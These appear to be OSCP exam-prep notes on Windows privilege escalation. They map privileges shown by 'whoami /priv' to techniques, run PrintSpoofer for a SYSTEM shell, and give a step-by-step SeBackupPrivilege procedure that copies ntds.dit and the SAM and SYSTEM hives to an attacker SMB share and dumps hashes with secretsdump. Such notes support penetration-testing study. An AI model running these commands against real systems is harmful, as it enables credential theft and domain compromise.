
## ✅ First: Run This Always

c

CopyEdit

`whoami /priv`

Look for these **interesting privileges**:

|Privilege|Escalation Technique|
|---|---|
|SeImpersonatePrivilege|**Token impersonation** (e.g., **PrintSpoofer**)|
|SeAssignPrimaryTokenPrivilege|**Primary token impersonation**|
|SeBackupPrivilege|Read all files (including SAM, SYSTEM)|
|SeRestorePrivilege|Restore file streams|
|SeDebugPrivilege|Debug processes (DLL injection)|
|SeLoadDriverPrivilege|Load unsigned drivers (kernel escalation)|
|SeTakeOwnershipPrivilege|Take ownership of system files|
|SeCreateTokenPrivilege|Rare; allows token creation|

---

## ✅ OSCP-Allowed Tools for Privilege Escalation from `whoami /priv`

### ### 🔹 1. **PrintSpoofer.exe** (Allowed as of 2025 OSCP)

- **Allowed?** ✅ Yes – explicitly permitted by OffSec for SeImpersonatePrivilege
    
- **Use for**: Escalating to SYSTEM via token impersonation
    
- **Command**:
    
    cmd
    
    CopyEdit
    
    `PrintSpoofer.exe -i -c cmd`
    
- **Note**: Only works if `SeImpersonatePrivilege` is enabled
    

---

### 🔹 2. **Juicy Potato / Rogue Potato / Potato Suite**

- **Allowed?** ❌ NO – these are **not allowed** in OSCP exam anymore
    
- **Why**: Too automated or abusive of COM services
    

---

### 🔹 3. **Manual Named Pipe Impersonation (Advanced PowerShell)**

- **Allowed?** ✅ Yes, if done manually
    
- **But**: Complex and time-consuming — not practical under exam time pressure
    

---

### 🔹 4. **PowerUp.ps1 (for privilege check only)**

- **Allowed?** ✅ If you run only **manual functions** (not auto)
    
- For example:
    
    powershell
    
    CopyEdit
    
    `Invoke-AllChecks       # ❌ Not allowed Get-ModifiableService  # ✅ Allowed (run individually)`
    

---

### ✅ Strategy Based on `whoami /priv`

| Privilege                                                 | Tool (OSCP Allowed)                                                                                                                          | Escalation Method                 |
| --------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------- |
| SeImpersonatePrivilege                                    | ✅ `PrintSpoofer.exe`                                                                                                                         | Start SYSTEM shell via named pipe |
| SeAssignPrimaryToken                                      | Manual impersonation (complex)                                                                                                               | Start process with SYSTEM token   |
| SeBackupPrivilege                                         | ✅ `reg save`, `accesschk`                                                                                                                    | Dump SYSTEM & SAM, extract hashes |
| SeDebugPrivilege                                          | Manual DLL injection/debug                                                                                                                   | Inject into SYSTEM process        |
| SeTakeOwnership                                           | `takeown`, `icacls`                                                                                                                          | Take over protected files         |
| ==SeMachineAccountPrivilege== and SeManageVolumePrivilege | https://github.com/CsEnox/SeManageVolumeExploit/releases/tag/public?source=post_page-----b95d3146cfe9--------------------------------------- |                                   |

---

## 🧠 Exam Tip

When `whoami /priv` shows `SeImpersonatePrivilege` **enabled**, immediately try `PrintSpoofer.exe`. It is fast, clean, and allowed.
### SeBackupPrivilege

https://github.com/k4sth4/SeBackupPrivilege

```
smbserver.py -smb2support Data $(pwd)
```

## Target
```
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
```


nano vss.dsh
```
set context persistent nowriters
set metadata c:\programdata\test.cab        
set verbose on
add volume c: alias test
create
expose %test% z:
```

```
unix2dos vss.dsh
```


Put in C:\ProgramData
```
diskshadow /s C:\programdata\vss.dsh
```

```
Copy-FileSeBackupPrivilege z:\Windows\NTDS\ntds.dit C:\ProgramData\ntds.dit
```

```
reg save HKLM\SYSTEM C:\ProgramData\SYSTEM
```

```
reg save HKLM\SAM C:\ProgramData\SAM
```


*On Target*
```
net use \\10.10.x.x\share_folder /u:user pass
copy C:\ProgramData\ntds.dit \\10.10.x.x\share_folder\ntds.dit
copy C:\ProgramData\SYSTEM \\10.10.x.x\share_folder\SYSTEM
copy C:\ProgramData\SAM \\10.10.x.x\share_folder\SAM
```


On System 

```
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

